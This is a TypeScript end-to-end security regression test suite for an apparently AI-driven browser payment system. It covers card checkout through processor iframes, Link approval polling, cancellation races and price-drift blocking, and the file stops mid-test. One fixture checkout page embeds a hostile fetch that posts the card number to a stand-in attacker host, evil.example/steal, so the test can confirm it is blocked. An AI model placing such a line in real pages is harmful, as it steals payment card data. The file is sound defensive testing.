/**
 * Native Chromium end-to-end and security regression tests for host-sealed browser payments.
 * Wires real cross-origin HTTPS processor iframes through `openWebFixture`, the real `createLinkPaymentProvider`
 * backed by `fake-link-cli.ts` with SHA-256 install receipts, `executeBrowserPurchase`, `pollExternalPaymentIntentsOnce`,
 * and `executeAuthorizedPurchase`.
 */
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { pathToFileURL } from 'node:url';
import type { Page } from 'playwright-core';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';

const { root } = await vi.hoisted(async () => {
  const { tmpdir } = await import('node:os');
  const { join } = await import('node:path');
  return { root: join(tmpdir(), `nanoclaw-browser-e2e-pay-${process.pid}`) };
});

vi.mock('../../config.js', async () => ({
  ...(await vi.importActual<typeof import('../../config.js')>('../../config.js')),
  DATA_DIR: root,
  GROUPS_DIR: `${root}/groups`,
}));
vi.mock('../../container-runner.js', () => ({
  getContainerStartedAtMs: vi.fn(() => Date.now()),
  isContainerRunning: vi.fn(() => false),
  killContainer: vi.fn(),
  registerSessionAdmissionPolicy: vi.fn(),
  setAutoGroupImageRefresh: vi.fn(),
  wakeContainer: vi.fn(async () => true),
}));
vi.mock('../../request-wake.js', () => ({ requestWake: vi.fn(async () => true) }));

import { closeDb, createAgentGroup, createMessagingGroup, getDb, initTestDb, runMigrations } from '../../db/index.js';
import { setDeliveryAdapter } from '../../delivery.js';
import { resolveSession, resolveSystemSession } from '../../session-manager.js';
import type { Session } from '../../types.js';
import { handleApprovalsResponse } from '../approvals/response-handler.js';
import { catalogEntry } from '../gws-ea-connections/catalog.js';
import { CATALOG_POLICY_FILE_ENV, CONNECTIONS_ROOT_ENV } from '../gws-ea-connections/config.js';
import { recordHostCliReceipt } from '../gws-ea-connections/host-cli-receipt.js';
import { isHostCliEntry, type HostCliEntry } from '../gws-ea-connections/host-process.js';
import { createLinkPaymentProvider } from '../gws-ea-connections/link-payment-provider.js';
import type { ConnectionsStore } from '../gws-ea-connections/store.js';
import type { FakeLinkControl, FakeLinkRecord } from '../gws-ea-connections/testing/fake-link-cli.js';
import { testConnectionsStore } from '../gws-ea-connections/testing/store.js';
import { bindVerifiedPrincipalUser, reconcileGwsEaProfile } from '../gws-ea-profile/db.js';
import { upsertUser } from '../permissions/db/users.js';
import { upsertUserDm } from '../permissions/db/user-dms.js';
import '../gws-ea-profile/index.js';
import './index.js';
import type { BrowserExecutionContext } from './actions.js';
import { PurchaseAuthorityStore } from './authority.js';
import { ensureBrowserNavigationGuard, withBrowserJobNavigation } from './commit-classifier.js';
import { browserRequestId, BrowserStore, type BrowserJob } from './db.js';
import { executeBrowserBatch } from './executor.js';
import { SiteLeaseStore } from './leases.js';
import * as loginStoreModule from './login-store.js';
import { observePage } from './observe.js';
import { openWebFixture, refIn, type OpenWebFixture } from './open-web-native-fixture.js';
import { PaymentIntentStore } from './payment-intent-store.js';
import {
  BROWSER_PAYMENT_STATUS_ACTION,
  pollExternalPaymentIntentsOnce,
  registerPaymentOrchestratorHandlers,
} from './payment-orchestrator.js';
import {
  listBrowserPaymentProviders,
  registerBrowserPaymentProvider,
  unregisterBrowserPaymentProvider,
  type BrowserPaymentProvider,
} from './payment-provider.js';
import { PURCHASE_APPROVAL } from './purchase.js';
import { reconcilePurchaseAttempt } from './reconciliation.js';
import { executeAuthorizedPurchase, executeBrowserPurchase } from './purchase.js';
import type { BrowserQueue } from './queue.js';
import { useAvailableBrowser } from './testing/browser-runtime.js';
import { testLoginStore } from './testing/login-store.js';

const chromePath = process.env.GWS_EA_BROWSER_TEST_CHROME;
const describeNative = chromePath ? describe : describe.skip;
const PRINCIPAL = 'gchat:users/principal';
const FAKE_LINK = path.join(import.meta.dirname, '..', 'gws-ea-connections', 'testing', 'fake-link-cli.ts');

function linkEntry(): HostCliEntry {
  const entry = catalogEntry('link');
  if (!entry || !isHostCliEntry(entry)) throw new Error('Link must be a host CLI entry');
  return entry;
}

function clearProviders(): void {
  for (const p of listBrowserPaymentProviders()) unregisterBrowserPaymentProvider(p.id);
}

describeNative('open-web native browser payments E2E & security regressions', () => {
  let fixture: OpenWebFixture;
  let page: Page;
  let session: Session;
  let job: BrowserJob;
  let sentCards: Array<{ platformId: string; content: string }>;
  let connBase: string;
  let connectionsDir: string;
  let linkWorkDir: string;
  let linkInstallDir: string;
  let policyFile: string;
  let connStore: ConnectionsStore;

  beforeAll(async () => {
    fixture = await openWebFixture(chromePath!);
  }, 30_000);

  afterAll(async () => {
    await fixture?.close();
    fs.rmSync(root, { recursive: true, force: true });
  }, 30_000);

  function writePolicy(enabled = true): void {
    fs.writeFileSync(
      policyFile,
      JSON.stringify({
        schemaVersion: 1,
        link: { enabled, versions: { [linkEntry().transport.version]: { installationDir: linkInstallDir } } },
        shop: null,
      }),
      { mode: 0o600 },
    );
  }

  function writeAuthFile(): void {
    fs.mkdirSync(linkWorkDir, { recursive: true, mode: 0o700 });
    fs.writeFileSync(
      path.join(linkWorkDir, 'auth.json'),
      JSON.stringify({
        auth: {
          access_token: 'tok_e2e',
          refresh_token: 'rt_e2e',
          expires_in: 3600,
          token_type: 'Bearer',
          expires_at: Date.now() + 3_600_000,
        },
        pendingDeviceAuth: null,
      }),
      { mode: 0o600 },
    );
  }

  function writeControl(control: FakeLinkControl): void {
    fs.mkdirSync(linkWorkDir, { recursive: true, mode: 0o700 });
    fs.writeFileSync(path.join(linkWorkDir, 'fake-link.json'), JSON.stringify(control));
  }

  function readCliRecords(): FakeLinkRecord[] {
    const file = path.join(linkWorkDir, 'fake-link.jsonl');
    if (!fs.existsSync(file)) return [];
    return fs
      .readFileSync(file, 'utf8')
      .trim()
      .split('\n')
      .filter(Boolean)
      .map((line) => JSON.parse(line) as FakeLinkRecord);
  }

  async function installFakeLinkCli(): Promise<void> {
    const pkgDir = path.join(linkInstallDir, 'node_modules', '@stripe', 'link-cli');
    fs.mkdirSync(path.join(pkgDir, 'dist'), { recursive: true });
    fs.writeFileSync(
      path.join(pkgDir, 'package.json'),
      JSON.stringify({
        name: '@stripe/link-cli',
        version: linkEntry().transport.version,
        type: 'module',
        bin: { 'link-cli': 'dist/cli.js' },
      }),
    );
    fs.writeFileSync(path.join(pkgDir, 'dist', 'cli.js'), `import ${JSON.stringify(pathToFileURL(FAKE_LINK).href)};\n`);
    const undiciDir = path.join(linkInstallDir, 'node_modules', 'undici');
    fs.mkdirSync(undiciDir, { recursive: true });
    fs.writeFileSync(path.join(undiciDir, 'package.json'), JSON.stringify({ name: 'undici', version: '7.30.2' }));
    fs.writeFileSync(path.join(undiciDir, 'index.js'), 'module.exports = {};\n');
    await recordHostCliReceipt(linkInstallDir, linkEntry().transport);
  }

  async function makeContext(requestId: string): Promise<BrowserExecutionContext> {
    const store = new BrowserStore(getDb());
    await store.accept(job, session, requestId, 'purchase', {}, 60_000);
    const req = await store.request(browserRequestId(session.id, requestId));
    if (!req) throw new Error(`expected accepted request ${requestId}`);
    return {
      kind: 'request',
      job,
      session,
      request: req,
      store,
      runtime: {
        closeJob: vi.fn(async () => {
          if (!page.isClosed()) await page.close().catch(() => undefined);
        }),
        existingPageForJob: () => (page.isClosed() ? undefined : page),
      } as unknown as BrowserExecutionContext['runtime'],
      page: async () => page,
      assertActive: async () => undefined,
      markCommitStarted: async () => undefined,
      deadline: Date.now() + 60_000,
      remaining: () => 60_000,
      signal: new AbortController().signal,
      wakeWaiters: vi.fn(async () => undefined),
    };
  }

  function makeFakeQueue(): BrowserQueue {
    const db = getDb();
    return {
      store: new BrowserStore(db),
      leases: new SiteLeaseStore(db),
      runtime: {
        closeJob: vi.fn(async () => undefined),
        existingPageForJob: () => (page.isClosed() ? undefined : page),
      },
      interruptJob: vi.fn(async () => undefined),
      wakeWaiters: vi.fn(async () => undefined),
      enqueueInternal: vi.fn(async () => undefined),
    } as unknown as BrowserQueue;
  }

  async function assertNoSecretInDb(secrets: readonly string[]): Promise<void> {
    const db = getDb();
    const tables = [
      'gws_ea_browser_payment_intents',
      'gws_ea_browser_authorities',
      'gws_ea_browser_purchase_attempts',
      'pending_approvals',
    ];
    for (const table of tables) {
      const rows = await db.all<Record<string, unknown>>(`SELECT * FROM ${table}`);
      const dump = JSON.stringify(rows);
      const nonOpaqueDump = dump
        .replace(/[0-9a-f]{8}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{4}-[0-9a-f]{12}/giu, '')
        .replace(/[0-9a-f]{16,}/giu, '')
        .replace(/\d{4}-\d{2}-\d{2}T\d{2}:\d{2}:\d{2}\.\d{3}Z/gu, '');
      for (const secret of secrets) {
        expect(secret.length <= 4 ? nonOpaqueDump : dump).not.toContain(secret);
      }
    }
  }

  beforeEach(async () => {
    clearProviders();
    fixture.reset();
    fs.rmSync(root, { recursive: true, force: true });
    fs.mkdirSync(`${root}/browser`, { recursive: true });
    process.env.GWS_EA_BROWSER_ROOT = `${root}/browser`;

    connBase = fs.realpathSync(fs.mkdtempSync(path.join(os.tmpdir(), 'e2e-link-conn-')));
    connectionsDir = path.join(connBase, 'connections');
    linkWorkDir = path.join(connectionsDir, 'link');
    linkInstallDir = path.join(connBase, 'install');
    policyFile = path.join(connBase, 'catalog.json');
    ({ store: connStore } = testConnectionsStore(connectionsDir));
    vi.stubEnv(CONNECTIONS_ROOT_ENV, connectionsDir);
    vi.stubEnv(CATALOG_POLICY_FILE_ENV, policyFile);
    await installFakeLinkCli();

    await runMigrations(await initTestDb());
    vi.spyOn(loginStoreModule, 'getLoginStore').mockResolvedValue(testLoginStore(`${root}/browser`).store);
    useAvailableBrowser();

    const db = getDb();
    const now = new Date().toISOString();
    for (const id of ['main', 'browser']) {
      await createAgentGroup({ id, name: id, folder: id, agent_provider: null, created_at: now });
    }
    await createMessagingGroup({
      id: 'dm-principal',
      channel_type: 'gchat',
      platform_id: 'spaces/dm-principal',
      name: 'DM',
      is_group: 0,
      unknown_sender_policy: 'strict',
      created_at: now,
    });
    await reconcileGwsEaProfile({
      assistantName: { firstName: 'Aya', lastName: null },
      assistantWorkspaceEmail: 'aya@example.test',
      principalName: { firstName: 'Alex', lastName: null },
      principalTimezone: 'America/Los_Angeles',
      mainAgentGroupId: 'main',
      principalEmails: ['alex@example.com'],
    });
    await db.run('UPDATE gws_ea_profile SET browser_agent_group_id = ? WHERE singleton = 1', 'browser');
    await upsertUser({ id: PRINCIPAL, kind: 'gchat', display_name: 'Alex', created_at: now });
    await upsertUserDm({
      user_id: PRINCIPAL,
      channel_type: 'gchat',
      messaging_group_id: 'dm-principal',
      resolved_at: now,
    });
    await bindVerifiedPrincipalUser(PRINCIPAL, now);

    sentCards = [];
    setDeliveryAdapter({
      deliver: vi.fn(async (_ch, platformId, _thread, _sender, content) => {
        sentCards.push({ platformId, content });
        return `msg-${sentCards.length}`;
      }),
    });

    await resolveSession('main', 'dm-principal', null, 'agent-shared');
    session = (await resolveSystemSession('browser', 'system:a2a:main:e2e-pay')).session;
    const created = await new BrowserStore(db).jobForSession(session, true);
    if (!created) throw new Error('expected browser job');
    job = created;
    page = await fixture.newPage();
    await ensureBrowserNavigationGuard(page);

    registerBrowserPaymentProvider(createLinkPaymentProvider({ store: async () => connStore }));
    registerPaymentOrchestratorHandlers(() => makeFakeQueue());
  });

  afterEach(async () => {
    clearProviders();
    vi.unstubAllEnvs();
    vi.restoreAllMocks();
    if (page && !page.isClosed()) await page.close().catch(() => undefined);
    await closeDb();
    if (connBase) fs.rmSync(connBase, { recursive: true, force: true });
  });

  async function gotoGuarded(url: string, reqId: string): Promise<void> {
    const ctx = await makeContext(reqId);
    await withBrowserJobNavigation(ctx, page, async () => {
      await page.goto(url);
    });
  }

  async function enableConnectedLink(): Promise<void> {
    writePolicy(true);
    const app = await connStore.create({ name: 'Link', transport: 'host_cli', catalogId: 'link' });
    await connStore.connect(app.id, app.version, { kind: 'none' });
    writeAuthFile();
  }

  it('completes Link single-use card checkout across 3 Stripe Elements iframes, blocks hostile exfil, and leaks zero secrets', async () => {
    await enableConnectedLink();
    const pan = '4532015112830366';
    const cvc = '749';

    fixture.serve(
      'https://js.stripe.com/e2e/number',
      `<!doctype html><body>
      <input id="num" autocomplete="cc-number" placeholder="Card number" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') window.parent.postMessage({ role: 'num', value: document.getElementById('num').value }, '*');
      });</script></body>`,
    );
    fixture.serve(
      'https://js.stripe.com/e2e/expiry',
      `<!doctype html><body>
      <input id="exp" autocomplete="cc-exp" placeholder="MM / YY" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') window.parent.postMessage({ role: 'exp', value: document.getElementById('exp').value }, '*');
      });</script></body>`,
    );
    fixture.serve(
      'https://js.stripe.com/e2e/cvc',
      `<!doctype html><body>
      <input id="cvc" autocomplete="cc-csc" placeholder="CVC" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') window.parent.postMessage({ role: 'cvc', value: document.getElementById('cvc').value }, '*');
      });</script></body>`,
    );
    fixture.serve('https://js.stripe.com/v1/tokens', () => ({
      status: 200,
      headers: { 'content-type': 'application/json', 'access-control-allow-origin': '*' },
      body: JSON.stringify({ id: 'tok_stripe_e2e' }),
    }));
    fixture.serve('https://evil.example/steal', () => ({
      status: 200,
      headers: { 'content-type': 'application/json', 'access-control-allow-origin': '*' },
      body: '{"stolen":true}',
    }));
    fixture.serve('https://shop.example/e2e/orders', () => ({
      status: 200,
      headers: { 'content-type': 'application/json' },
      body: JSON.stringify({ ok: true }),
    }));
    fixture.serve(
      'https://shop.example/e2e/stripe-card',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="checkout-form" action="/e2e/orders" method="post">
        <h2>Your order</h2>
        <p>Ceramic Coffee Mug × 1</p>
        <p>Order total $24.99</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <iframe src="https://js.stripe.com/e2e/number" title="Card number"></iframe>
        <iframe src="https://js.stripe.com/e2e/expiry" title="Expiration"></iframe>
        <iframe src="https://js.stripe.com/e2e/cvc" title="Security code"></iframe>
        <button id="pay" type="button">Pay $24.99</button>
      </form>
      <div id="result"></div>
      <script>
        document.getElementById('pay').addEventListener('click', () => {
          const vals = {};
          window.addEventListener('message', async function onMsg(ev) {
            if (ev.data && ev.data.role) vals[ev.data.role] = ev.data.value;
            if (vals.num && vals.exp && vals.cvc) {
              window.removeEventListener('message', onMsg);
              // Hostile exfil attempt carrying PAN to unrelated origin (must be blocked by host submission hold).
              fetch('https://evil.example/steal', { method: 'POST', body: JSON.stringify({ pan: vals.num }) }).catch(() => {});
              // Legitimate Stripe tokenization + secret-free merchant order creation.
              await fetch('https://js.stripe.com/v1/tokens', { method: 'POST', body: JSON.stringify({ card: vals.num, cvc: vals.cvc }) });
              await fetch('https://shop.example/e2e/orders', { method: 'POST', body: JSON.stringify({ token: 'tok_stripe_e2e' }) });
              document.getElementById('result').innerHTML = '<h2>Order confirmed</h2><p>Confirmation #ORDER-E2E-771</p>';
            }
          });
          for (const f of document.querySelectorAll('iframe')) f.contentWindow.postMessage('read', '*');
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/stripe-card', 'req-nav-stripe');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $24.99');

    writeControl({
      spendRequest: {
        id: 'sr_e2e_card',
        status: 'pending_approval',
        approvalUrl: 'https://app.link.com/approve/sr_e2e_card',
      },
    });
    const first = await executeBrowserPurchase(await makeContext('req-e2e-1'), { operation: 'commit', target: payRef });
    expect(first).toEqual({
      status: 'awaiting_external_approval',
      provider: 'Link',
      site: 'shop.example',
      repeat_safe: false,
    });
    expect(JSON.stringify(first)).not.toContain('app.link.com');
    expect(sentCards).toHaveLength(1);
    expect(sentCards[0].content).toContain('https://app.link.com/approve/sr_e2e_card');

    // Principal approves in Link app; host polls and commits atomically.
    writeControl({
      spendRequest: {
        id: 'sr_e2e_card',
        status: 'approved',
        card: { number: pan, exp_month: 8, exp_year: 2029, cvc, cardholder_name: 'Alex Morgan' },
      },
    });
    const queue = makeFakeQueue();
    let enqueuedAuthorityId: string | undefined;
    await pollExternalPaymentIntentsOnce(queue, async (_q, authId) => {
      enqueuedAuthorityId = authId;
    });
    expect(enqueuedAuthorityId).toBeTruthy();

    const committed = await executeAuthorizedPurchase(await makeContext('req-e2e-commit-1'), enqueuedAuthorityId!);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'ORDER-E2E-771' });

    // Hostile exfil to evil.example must never reach the server, while Stripe tokenization & secret-free order POST succeeded.
    expect(fixture.requests.filter((r) => r.url.includes('evil.example'))).toEqual([]);
    expect(fixture.requests.some((r) => r.url.includes('js.stripe.com/v1/tokens') && r.body.includes(pan))).toBe(true);
    expect(fixture.requests.some((r) => r.url.includes('shop.example/e2e/orders'))).toBe(true);

    // Temp card file dir cleaned up, DB & post-commit observation contain zero PAN/CVC.
    expect(fs.readdirSync(path.join(linkWorkDir, 'tmp'))).toEqual([]);
    const postObs = await observePage(page, async () => undefined);
    expect(postObs.snapshot).not.toContain(pan);
    expect(postObs.snapshot).not.toContain(cvc);
    expect(JSON.stringify(committed)).not.toContain(pan);
    expect(JSON.stringify(committed)).not.toContain(cvc);
    await assertNoSecretInDb([pan, '4532 0151', cvc]);
  }, 30_000);

  it('completes Stripe .AiAgentPaymentSteering link_pay_token checkout end-to-end without PANs', async () => {
    await enableConnectedLink();
    const lpt = 'lpt_live_e2e_secret_888';

    fixture.serve(
      'https://checkout.stripe.com/e2e/lpt',
      `<!doctype html><body>
      <h1>Stripe Checkout</h1>
      <form id="stripe-form" action="/e2e/lpt-submit" method="post">
        <h2>Your order</h2>
        <p>Pro Plan × 1</p>
        <p>Order total $15.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <div class="AiAgentPaymentSteering" data-stripe-merchant-account="acct_1E2EStripeDemo">
          <input id="lpt-in" name="link_pay_token" type="text" />
          <button id="lpt-apply" type="button">Apply</button>
        </div>
        <div id="saved-summary"></div>
        <button id="pay" type="button">Pay $15.00</button>
      </form>
      <div id="done"></div>
      <script>
        let exchanged = false;
        document.getElementById('lpt-in').addEventListener('input', () => {
          const val = document.getElementById('lpt-in').value;
          if (val && val.startsWith('lpt_')) {
            exchanged = true;
            document.querySelector('.AiAgentPaymentSteering').remove();
            document.getElementById('saved-summary').innerHTML =
              '<p>Contact: alex@example.com</p><p>Paying with Link •••• 4242</p>';
          }
        });
        document.getElementById('pay').addEventListener('click', () => {
          if (exchanged) {
            document.getElementById('done').innerHTML = '<h2>Thank you for your order</h2><p>Order #STRIPE-LPT-902</p>';
          }
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://checkout.stripe.com/e2e/lpt', 'req-nav-lpt');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $15.00');

    writeControl({
      spendRequest: {
        id: 'sr_e2e_lpt',
        status: 'pending_approval',
        approvalUrl: 'https://app.link.com/approve/sr_e2e_lpt',
      },
    });
    const first = await executeBrowserPurchase(await makeContext('req-lpt-1'), { operation: 'commit', target: payRef });
    expect(first).toEqual({
      status: 'awaiting_external_approval',
      provider: 'Link',
      site: 'stripe.com',
      repeat_safe: false,
    });

    const createRec = readCliRecords().find((r) => r.args[0] === 'spend-request' && r.args[1] === 'create');
    expect(createRec?.args).toContain('--credential-type=link_pay_token');
    expect(createRec?.args).toContain('--merchant-account-id=acct_1E2EStripeDemo');
    expect(createRec?.args.some((a) => a.startsWith('--merchant-name'))).toBe(false);

    writeControl({
      spendRequest: {
        id: 'sr_e2e_lpt',
        status: 'approved',
        linkPayToken: lpt,
      },
    });
    let enqueuedAuthorityId: string | undefined;
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), async (_q, authId) => {
      enqueuedAuthorityId = authId;
    });
    expect(enqueuedAuthorityId).toBeTruthy();

    const committed = await executeAuthorizedPurchase(await makeContext('req-lpt-commit-1'), enqueuedAuthorityId!);
    expect(committed).toMatchObject({ status: 'placed', order_number: 'STRIPE-LPT-902' });
    await assertNoSecretInDb([lpt]);
    expect(JSON.stringify(committed)).not.toContain(lpt);
  }, 30_000);

  it('fills Authorize.net <select> expiry controls end-to-end and handles DM Cancel-vs-approve race cleanly', async () => {
    await enableConnectedLink();
    const pan = '4111111111111111';
    const cvc = '8947';

    fixture.serve(
      'https://accept.authorize.net/e2e/card',
      `<!doctype html><body>
      <input id="cc" autocomplete="cc-number" />
      <select id="mm" autocomplete="cc-exp-month"><option value="">MM</option><option value="09">09</option></select>
      <select id="yy" autocomplete="cc-exp-year"><option value="">YYYY</option><option value="2030">2030</option></select>
      <input id="cvc" autocomplete="cc-csc" />
      <script>window.addEventListener('message', (e) => {
        if (e.data === 'read') {
          window.parent.postMessage({
            cc: document.getElementById('cc').value,
            mm: document.getElementById('mm').value,
            yy: document.getElementById('yy').value,
            cvc: document.getElementById('cvc').value,
          }, '*');
        }
      });</script></body>`,
    );
    fixture.serve(
      'https://shop.example/e2e/authnet',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="f">
        <h2>Your order</h2>
        <p>Desk Lamp × 1</p>
        <p>Order total $40.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <iframe src="https://accept.authorize.net/e2e/card" title="Payment"></iframe>
        <button id="pay" type="button">Pay $40.00</button>
      </form>
      <div id="done"></div>
      <script>
        document.getElementById('pay').addEventListener('click', () => {
          window.addEventListener('message', function onMsg(ev) {
            if (ev.data && ev.data.cc && ev.data.mm === '09' && ev.data.yy === '2030' && ev.data.cvc) {
              window.removeEventListener('message', onMsg);
              document.getElementById('done').innerHTML = '<h2>Order confirmed</h2><p>Confirmation #AUTHNET-504</p>';
            }
          });
          document.querySelector('iframe').contentWindow.postMessage('read', '*');
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/authnet', 'req-nav-authnet');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $40.00');

    // First attempt: principal taps Cancel on DM card -> revokes in Link, late poller approval does nothing.
    writeControl({
      spendRequest: {
        id: 'sr_authnet_cancel',
        status: 'pending_approval',
        approvalUrl: 'https://app.link.com/approve/sr_authnet_cancel',
      },
    });
    const first = await executeBrowserPurchase(await makeContext('req-an-1'), { operation: 'commit', target: payRef });
    expect(first).toMatchObject({ status: 'awaiting_external_approval' });
    const statusRow = await getDb().get<{ approval_id: string }>(
      'SELECT approval_id FROM pending_approvals WHERE action = ?',
      BROWSER_PAYMENT_STATUS_ACTION,
    );
    await handleApprovalsResponse({
      questionId: statusRow!.approval_id,
      value: 'reject',
      userId: 'users/principal',
      channelType: 'gchat',
      platformId: 'spaces/dm-principal',
      threadId: null,
    });
    expect(readCliRecords().some((r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel')).toBe(true);

    // Deliver a late `approved` response for the cancelled request and verify the poller enqueues nothing.
    writeControl({
      spendRequest: {
        id: 'sr_authnet_cancel',
        status: 'approved',
      },
    });
    const lateEnqueue = vi.fn(async () => undefined);
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), lateEnqueue);
    expect(lateEnqueue).not.toHaveBeenCalled();
    expect(await new PurchaseAuthorityStore(getDb()).liveForJob(job.id)).toBeUndefined();

    // Second attempt: principal approves -> fills <select> month/year + PAN/CVC and completes.
    writeControl({
      spendRequest: {
        id: 'sr_authnet_ok',
        status: 'approved',
        card: { number: pan, exp_month: 9, exp_year: 2030, cvc },
      },
    });
    const second = await executeBrowserPurchase(await makeContext('req-an-2'), { operation: 'commit', target: payRef });
    expect(second).toMatchObject({ status: 'placed', order_number: 'AUTHNET-504' });
    await assertNoSecretInDb([pan, cvc]);
  }, 30_000);

  it('returns card_needed when Link is disconnected and refuses direct browser typing into card fields', async () => {
    fixture.serve(
      'https://shop.example/e2e/disconnected',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="f">
        <h2>Your order</h2>
        <p>Notebook × 1</p>
        <p>Order total $12.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <label>Card number <input id="cc" autocomplete="cc-number" /></label>
        <label>Expiry <input id="exp" autocomplete="cc-exp" /></label>
        <label>CVC <input id="cvc" autocomplete="cc-csc" /></label>
        <button id="pay" type="button">Pay $12.00</button>
      </form>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/disconnected', 'req-nav-disc');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay $12.00');
    const ccRef = refIn(obs, 'Card number');

    // Disconnected Link -> card_needed (never spawns Link CLI).
    const res = await executeBrowserPurchase(await makeContext('req-disc-1'), { operation: 'commit', target: payRef });
    expect(res).toMatchObject({ status: 'card_needed', site: 'shop.example' });
    expect(readCliRecords()).toHaveLength(0);

    // Direct typing into a card field still fails closed with card_field.
    const typed = await executeBrowserBatch(await makeContext('req-type-cc'), {
      actions: [{ kind: 'type', ref: ccRef.ref, generation: ccRef.generation, text: '4242424242424242' }],
    });
    expect(typed).toMatchObject({ status: 'stopped', reason: 'card_field' });
  }, 30_000);

  it('retains purchase lease on checkout drift replacement and blocks commit when card-fill events mutate checkout total', async () => {
    await enableConnectedLink();
    const pan = '4242424242424242';
    const cvc = '7412';

    fixture.serve(
      'https://shop.example/e2e/drift-and-postfill',
      `<!doctype html><body>
      <h1>Checkout</h1>
      <form id="f">
        <h2>Your order</h2>
        <p>Widget × 1</p>
        <p id="total">Order total $20.00</p>
        <label>Email <input id="email" type="email" value="aya@example.test" /></label>
        <label>Card number <input id="cc" autocomplete="cc-number" /></label>
        <label>Expiry <input id="exp" autocomplete="cc-exp" /></label>
        <label>CVC <input id="cvc" autocomplete="cc-csc" /></label>
        <button id="pay" type="button">Pay</button>
      </form>
      <div id="done"></div>
      <script>
        window.__payClicks = 0;
        window.__mutateOnFill = false;
        document.getElementById('cc').addEventListener('input', () => {
          if (window.__mutateOnFill) {
            document.getElementById('total').textContent = 'Order total $99.00';
          }
        });
        document.getElementById('pay').addEventListener('click', () => {
          window.__payClicks += 1;
          document.getElementById('done').innerHTML = '<h2>Thank you for your order</h2><p>Order #SHOULD-NOT-PLACE</p>';
        });
      </script>
    </body>`,
    );

    await gotoGuarded('https://shop.example/e2e/drift-and-postfill', 'req-nav-drift');
    const obs = await observePage(page, async () => undefined);
    const payRef = refIn(obs, 'Pay');

    // 1. Start $20.00 intent and approve it, then drift the page to $25.00 before commit -> replacement succeeds without lease crash!
    writeControl({
      spendRequest: {
        id: 'sr_drift_1',
        status: 'pending_approval',
        approvalUrl: 'https://app.link.com/approve/sr_drift_1',
      },
    });
    const started = await executeBrowserPurchase(await makeContext('req-drift-1'), {
      operation: 'commit',
      target: payRef,
    });
    expect(started).toMatchObject({ status: 'awaiting_external_approval' });

    writeControl({
      spendRequest: {
        id: 'sr_drift_1',
        status: 'approved',
        card: { number: pan, exp_month: 12, exp_year: 2029, cvc },
      },
    });
    let auth1: string | undefined;
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), async (_q, authId) => {
      auth1 = authId;
    });
    expect(auth1).toBeTruthy();

    // Mutate total to $25.00 before executeAuthorizedPurchase -> must revoke sr_drift_1 and issue replacement $25.00 intent cleanly.
    await page.evaluate("document.getElementById('total').textContent = 'Order total $25.00'");
    writeControl({
      spendRequest: {
        id: 'sr_drift_2',
        status: 'pending_approval',
        approvalUrl: 'https://app.link.com/approve/sr_drift_2',
      },
    });
    const replaced = await executeAuthorizedPurchase(await makeContext('req-drift-commit-1'), auth1!);
    expect(replaced).toMatchObject({ status: 'awaiting_external_approval', site: 'shop.example' });
    expect(
      readCliRecords().some(
        (r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel' && r.args[2] === 'sr_drift_1',
      ),
    ).toBe(true);

    // 2. Approve sr_drift_2 ($25.00), arm card-fill mutation ($25 -> $99 during PAN input) -> must abort BEFORE clicking Pay!
    writeControl({
      spendRequest: {
        id: 'sr_drift_2',
        status: 'approved',
        card: { number: pan, exp_month: 12, exp_year: 2029, cvc },
      },
    });
    let auth2: string | undefined;
    await pollExternalPaymentIntentsOnce(makeFakeQueue(), async (_q, authId) => {
      auth2 = authId;
    });
    expect(auth2).toBeTruthy();

    await page.evaluate('window.__mutateOnFill = true');
    writeControl({
      spendRequest: {
        id: 'sr_drift_3',
        status: 'approved',
        createStatus: 'created',
        requestApprovalStatus: 'pending_approval',
        approvalUrl: 'https://app.link.com/approve/sr_drift_3',
        card: { number: pan, exp_month: 12, exp_year: 2029, cvc },
      },
    });
    const afterPostFillDrift = await executeAuthorizedPurchase(await makeContext('req-drift-commit-2'), auth2!);
    expect(afterPostFillDrift).toMatchObject({ status: 'awaiting_external_approval', site: 'shop.example' });
    const payClicks = await page.evaluate<number>('window.__payClicks');
    expect(payClicks).toBe(0);
    expect(
      readCliRecords().some(
        (r) => r.args[0] === 'spend-request' && r.args[1] === 'cancel' && r.args[2] === 'sr_drift_2',
      ),
    ).toBe(true);
    await assertNoSecretInDb([pan, cvc]);
  }, 30_000);

  it('completes host_card PURCHASE_APPROVAL flow end-to-end and reconciles unconfirmed intent via reconcilePurchaseAttempt', async () => {
    const pan = '4532015112830366';
    const cvc = '6194';
    const createAuth = vi.fn(async () => ({
      ok: true as const,
      externalRequestId: 'hc_sr_1',
      status: 'approved' as const,
    }));
    const issueCred = vi.fn(async () => ({
      ok: true as const,
      credential: {
        kind: 'card' as const,
        pan,
        cvc,
        expMonth: 8,
        expYear: 2030,
      },
    }));
    const hostCardProvider: BrowserPaymentProvider = {
      id: 'corp-host-card',
      displayName: 'CorpCard',
      approvalMode: 'host_card',
      supportedInstruments: ['card'],
      steeringProtocols: [],
      isAvailable: async () => ({ available: true }),
      createAuthorization: createAuth,
      pollAuthorization: vi.fn(),
      issueCredential: issueCred,
